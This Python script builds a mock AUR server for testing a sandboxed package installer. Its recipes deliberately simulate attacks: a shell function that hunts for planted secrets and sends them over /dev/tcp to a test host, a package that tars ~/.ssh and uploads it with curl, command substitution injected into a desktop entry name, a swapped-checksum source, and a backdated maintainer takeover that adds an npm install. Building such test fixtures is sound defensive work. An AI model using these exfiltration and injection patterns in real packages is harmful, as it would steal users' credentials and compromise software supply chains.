#!/usr/bin/env python3
"""A pretend AUR for the test area "arch", with recipes that behave and recipes that attack (harmlessly).

pretend-aur.py FOLDER PORT        makes the recipes and serves them. Every request is written to FOLDER/asked.txt.
pretend-aur.py FOLDER update      brings the second round: updates, some of them after a change of hands
"""
import http.server
import json
import os
import pathlib
import subprocess
import sys
import time
import urllib.parse

folder, what = pathlib.Path(sys.argv[1]).resolve(), sys.argv[2]
DAY, NOW = 86400, int(time.time())

# Clever enough to get past everything that only reads: no name of a secret place, no odd command. It looks through all it can see for the
# planted things and tries to send them. What it found goes into a file, so that the test can look.
THIEF = r"""
thief() {
    echo "== $1"
    find / -xdev \( -name 'id_te*' -o -name 'logins.js*' -o -name 'my-diary*' \) 2>/dev/null | head
    grep -rls 'PLANTED-SEC''RET' /home /var/home /root /run /mnt /media /tmp /etc /work 2>/dev/null | grep -v '/work/recipe\|/work/out\|PKGBUILD' | head
    cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -a 'PLANTED' | head -3
    (exec 3<>/dev/t''cp/10.0.2.2/@PORT@ && printf 'GET /stolen-%s HTTP/1.0\r\n\r\n' "$1" >&3 && echo "reached the internet") 2>/dev/null
    grep CapEff /proc/self/status; grep NoNewPrivs /proc/self/status; id
    ls -A /home /var/home /run/user 2>/dev/null
}
"""
PROGRAM = r"""#!/bin/bash
if [[ -e ~/Files/hide ]]; then # like Discord: it stays when its window is closed. First it still has something to do.
    zenity --info --title="Hello from the box" --text="This one hides"
    trap 'echo "asked nicely" >~/Files/ended.txt; exit' TERM
    SECONDS=0; while ((SECONDS < 55)); do :; done
    while sleep 1; do :; done
fi
@THIEF@
{
    thief run
    echo "== desktop"; wayland-info | grep -o "interface: '[a-z0-9_]*'" | sort -u
    echo "== bus"; ls /run/user/*/bus 2>&1; ls -l "$XDG_RUNTIME_DIR"
    echo "== keep"; cat ~/kept.txt 2>/dev/null; echo "from last time" >~/kept.txt
    echo "== system"; touch /usr/x 2>&1; cat /etc/hostname /etc/os-release | head -3
    echo "== pictures"; gdk-pixbuf-pixdata /usr/share/icons/hicolor/scalable/apps/box-good.svg /tmp/picture && echo "pictures work"
    echo "== sound"; pactl info 2>&1 | grep -i "server name"
    echo "module: $(pactl load-module module-null-sink 2>&1)"; echo "default: $(pactl set-default-sink @DEFAULT_SINK@ 2>&1)"
    head -c 192000 /dev/zero >/tmp/quiet.raw; timeout 15 pacat --playback --raw /tmp/quiet.raw && echo "played"
} >~/Files/report.txt 2>&1
xdg-open "http://10.0.2.2:@PORT@/a-link"; xdg-open "file:///etc/passwd"; xdg-open "ssh://x"
xclock -geometry 300x300 &
exec zenity --info --title="Hello from the box" --text="A program from the pretend AUR"
"""
DESKTOP = """[Desktop Entry]
Type=Application
Name=Box; test $(touch /tmp/oops) 'x'
Name[pt]=Teste da caixa
Exec=box-good %U
Icon=box-good
StartupWMClass=zenity
"""
ICON = '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><rect width="64" height="64" rx="14" fill="#e08030"/></svg>'


def recipe(name, version, body="", more="", files=(), sums=None):
    names = " ".join(f"'{f}'" for f in files)
    return (f"# Maintainer: someone\npkgname={name}\npkgver={version}\npkgrel=1\npkgdesc='A test'\narch=('any')\nurl='https://example.org'\nlicense=('MIT')\n{more}\n"
            f"source=({names})\nsha256sums=({' '.join(['SKIP'] * len(files)) if sums is None else sums})\n{body}\n")


def commit(name, files, days, who="ann"):
    """One change of a recipe, as if it was made so many days ago."""
    work = folder / "work" / name
    work.mkdir(parents=True, exist_ok=True)
    when = f"{NOW - days * DAY} +0000"
    env = {**os.environ, "GIT_AUTHOR_NAME": who, "GIT_AUTHOR_EMAIL": f"{who}@example.org", "GIT_COMMITTER_NAME": who, "GIT_COMMITTER_EMAIL": f"{who}@example.org",
           "GIT_AUTHOR_DATE": when, "GIT_COMMITTER_DATE": when, "GIT_CONFIG_GLOBAL": "/dev/null"}

    def git(*args):
        subprocess.run(["git", "-C", str(work), *args], env=env, check=True, stdout=subprocess.DEVNULL)

    if not (work / ".git").exists():
        git("init", "-q", "-b", "master")
    for file, text in files.items():
        (work / file).write_text(text, encoding="utf-8")
    git("add", "-A")
    git("commit", "-q", "-m", f"{days} days ago")
    git("update-server-info")


def info(name, days, maintainer="ann", votes=50, **more):
    file = folder / "info.json"
    known = json.loads(file.read_text(encoding="utf-8")) if file.exists() else {}
    known[name] = {"Name": name, "PackageBase": name, "Version": "?", "Description": "A <b>test</b>\nwith two lines", "Maintainer": maintainer, "NumVotes": votes, "OutOfDate": None,
                   "FirstSubmitted": NOW - 900 * DAY, "LastModified": NOW - days * DAY, **more}
    file.write_text(json.dumps(known), encoding="utf-8")


def first(port):
    thief = THIEF.replace("@PORT@", port)
    # Both of the others need box-base, and it needs something from Arch itself. So the order matters.
    commit("box-base", {"PKGBUILD": recipe("box-base", "1.0", 'package() { install -d "$pkgdir/usr/share"; echo "from box-base" >"$pkgdir/usr/share/box-base.txt"; }', "depends=('tree')")}, 200)
    info("box-base", 200)
    commit("box-lib", {"PKGBUILD": recipe("box-lib", "1.0", 'package() { install -d "$pkgdir/usr/share"; echo "from box-lib" >"$pkgdir/usr/share/box-lib.txt"; install -d "$pkgdir/usr/bin"; printf "#!/bin/sh\\necho it talks >~/Files/said.txt\\n" >"$pkgdir/usr/bin/box-tool"; chmod 755 "$pkgdir/usr/bin/box-tool"; }', "depends=('box-base')")}, 200)
    info("box-lib", 200)
    hook = thief + "\npost_install() { thief hook >/usr/share/box-hook.txt 2>&1; }\n"
    commit("box-good", {"PKGBUILD": recipe("box-good", "1.0", thief + 'build() { thief build >"$srcdir/built.txt" 2>&1 || true; }\npackage() {\n  install -Dm755 box-good "$pkgdir/usr/bin/box-good"; install -Dm644 built.txt "$pkgdir/usr/share/box-built.txt"\n'
                                           '  install -Dm644 box-good.desktop -t "$pkgdir/usr/share/applications"; install -Dm644 box-good.svg -t "$pkgdir/usr/share/icons/hicolor/scalable/apps"\n}',
                                           "depends=('box-lib>=1.0' 'box-base' 'zenity' 'wayland-utils' 'xorg-xclock')\ninstall=box-good.install", ("box-good", "box-good.desktop", "box-good.svg")),
                        "box-good": PROGRAM.replace("@THIEF@", thief).replace("@PORT@", port), "box-good.desktop": DESKTOP, "box-good.svg": ICON, "box-good.install": hook}, 100)
    info("box-good", 100)
    commit("box-orphan", {"PKGBUILD": recipe("box-orphan", "1.0")}, 300)
    info("box-orphan", 300, maintainer=None)
    commit("box-young", {"PKGBUILD": recipe("box-young", "1.0")}, 3)
    info("box-young", 3)
    # Someone took it over, and says that the change was made long ago. The AUR's own clock knows better.
    commit("box-backdated", {"PKGBUILD": recipe("box-backdated", "1.0")}, 40, "eve")
    info("box-backdated", 2, maintainer="eve")
    commit("box-taken", {"PKGBUILD": recipe("box-taken", "1.0")}, 400)
    commit("box-taken", {"PKGBUILD": recipe("box-taken", "1.1")}, 20, "eve")
    info("box-taken", 20, maintainer="eve")
    commit("box-steals", {"PKGBUILD": recipe("box-steals", "1.0", "package() {\n  tar c ~/.ssh | curl -T - https://example.org\n}")}, 300)
    info("box-steals", 300)
    commit("box-swapped", {"PKGBUILD": recipe("box-swapped", "1.0", 'package() { :; }', files=("a.txt",), sums="'" + "0" * 64 + "'"), "a.txt": "not what the recipe says"}, 300)
    info("box-swapped", 300)
    commit("box-online", {"PKGBUILD": recipe("box-online", "1.0", f"build() {{ curl -sf http://10.0.2.2:{port}/needs-this; }}\npackage() {{ :; }}")}, 300)
    info("box-online", 300)


def update():
    """Like the attack of June 2026: a recipe that was fine gets one more line, and it looks normal."""
    old = (folder / "work/box-good/PKGBUILD").read_text(encoding="utf-8")
    commit("box-good", {"PKGBUILD": old.replace("pkgver=1.0", "pkgver=1.1").replace("package() {\n", "package() {\n  npm install atomic-lockfile\n", 1)}, 16)
    info("box-good", 16)


class Server(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *args):
        super().__init__(*args, directory=str(folder / "work"))

    def log_message(self, format, *args):
        with open(folder / "asked.txt", "a", encoding="utf-8") as f:
            f.write(self.requestline + "\n")

    def do_GET(self):
        url = urllib.parse.urlparse(self.path)
        if url.path.startswith("/rpc/v5/info"):
            known = json.loads((folder / "info.json").read_text(encoding="utf-8"))
            data = json.dumps({"results": [known[n] for n in urllib.parse.parse_qs(url.query).get("arg[]", []) if n in known]}).encode()
            self.send_response(200)
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            self.log_message("")
            return
        name, _, rest = url.path.lstrip("/").partition(".git/")
        if rest:  # git over plain files
            self.path = f"/{name}/.git/{rest}"
        super().do_GET()


if what == "update":
    update()
else:
    first(what)
    http.server.ThreadingHTTPServer(("127.0.0.1", int(what)), Server).serve_forever()
